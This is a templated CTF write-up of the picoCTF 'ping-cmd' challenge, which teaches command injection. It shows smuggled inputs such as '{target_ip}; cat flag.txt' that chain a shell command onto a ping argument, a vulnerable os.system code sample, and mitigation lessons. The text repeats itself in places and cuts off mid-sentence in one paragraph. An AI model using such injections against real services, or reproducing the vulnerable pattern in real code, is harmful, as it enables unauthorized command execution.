# ping-cmd

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA52E7D518A86EC4`
> Repository: La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC
> Original path: General Skills/ping_cmd.md
> Source: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/General%20Skills/ping_cmd.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what happens if you get a little creative with your input? Connect to the service: nc mysterious-sea.picoctf.net 65387

## Concept

Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what happens if you get a little creative with your input? Connect to the service: nc mysterious-sea.picoctf.net 65387

## Objective

Reproduce the documented solution for ping-cmd and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Connection
- Initial Connection (command 2)
- Observing Command Injection
- Extracting the Flag

## Tools

netcat, python, file

## Phases

### analysis: Initial Connection

After connecting to the service, the program asks for an IP address: Output: Testing the allowed input: Output: The server appears to run a ping command using the user input.

```bash
nc mysterious-sea.picoctf.net 65387
```

**Expected:** Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'):
...
{target_ip}

### analysis: Initial Connection (command 2)

After connecting to the service, the program asks for an IP address: Output: Testing the allowed input: Output: The server appears to run a ping command using the user input.

Documented artifact:
PING {target_ip} ({target_ip}) 56(84) bytes of data.
64 bytes from {target_ip}: icmp_seq=1 ttl=111 time=9.59 ms
64 bytes from {target_ip}: icmp_seq=2 ttl=111 time=9.60 ms

**Expected:** Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'):
...
{target_ip}

### exploitation: Observing Command Injection

The prompt claims only {target_ip} is allowed, but the input is likely passed directly into a shell command. Typical vulnerable code would look like: If the input is executed in a shell, command separators like ; allow additional commands to run. Test injection: Output: This confirms command injection is possible.

```python
os.system("ping " + user_input)
```

**Expected:** {target_ip}; ls
...
flag.txt
script.sh

### flag_recovery: Extracting the Flag

Now that arbitrary commands can be executed, read the flag file: Output:

Documented artifact:
<REDACTED_FLAG>

**Expected:** {target_ip}; cat flag.txt

### analysis: Key Takeaways

User input was passed directly into a shell command. The semicolon ; allowed execution of additional commands. This is a classic command injection vulnerability. Example vulnerable command: The shell executes both commands sequentially. Command injection is a common vulnerability when: User input is concatenated into shell commands Input validation is insufficient Shell execution functions like system(), exec(), or popen() are used Proper mitigation includes: Avoiding shell execution with user i

**Expected:** ping {target_ip}; cat flag.txt

## Lessons Learned

- User input was passed directly into a shell command.
- The semicolon ; allowed execution of additional commands.
- This is a classic command injection vulnerability.
- User input is concatenated into shell commands
- Input validation is insufficient
- Shell execution functions like system(), exec(), or popen() are used
- Avoiding shell execution with user input
- Using parameterized system calls

## Source

- Repository: `La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC`
- Path: `General Skills/ping_cmd.md`
- Commit: `d7983165cb1784b022a2faaf485b62fcc30280e2`
- URL: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/General%20Skills/ping_cmd.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
